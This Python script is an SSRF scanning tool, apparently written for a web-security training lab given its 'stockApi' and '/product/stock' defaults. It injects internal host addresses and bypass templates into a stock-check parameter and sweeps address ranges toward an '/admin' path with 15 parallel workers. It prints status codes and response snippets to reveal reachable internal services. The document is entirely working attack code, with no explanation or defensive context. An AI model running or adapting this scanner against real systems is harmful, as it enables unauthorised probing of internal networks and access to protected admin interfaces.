#!/usr/bin/env python3
import argparse
from concurrent.futures import ThreadPoolExecutor

from ..client import base_parser
from . import vectors

WORKERS = 15


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/product/stock")
    ap.add_argument("--param", default="stockApi")
    ap.add_argument("--body", default=vectors.BODY)
    ap.add_argument("--scheme", default="http")
    ap.add_argument("--target-path", default="/admin")
    ap.add_argument("--list", default="internal", help="data file of internal hosts; entries may be A.B.C.lo-hi[:port] ranges")
    ap.add_argument("--template", help="feed each host into a bypass pattern via the {host} placeholder")
    args = ap.parse_args()
    authorities = vectors.expand_hosts(vectors.load(args.list))

    def fire(a: str):
        target = args.template.replace("{host}", a) if args.template else f"{args.scheme}://{a}{args.target_path}"
        try:
            r = vectors.send(args.url, args.path, args.param, target, body=args.body, session=args.session)
            return a, r.status_code, len(r.text), r.text[:60].replace("\n", " ")
        except Exception as e:  # noqa: BLE001
            return a, "ERR", 0, str(e)[:60]

    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        rows = list(ex.map(fire, authorities))
    for a, st, ln, snip in rows:
        print(f"{a:<28} {st:>4} {ln:>7}  {snip}")


if __name__ == "__main__":
    main()
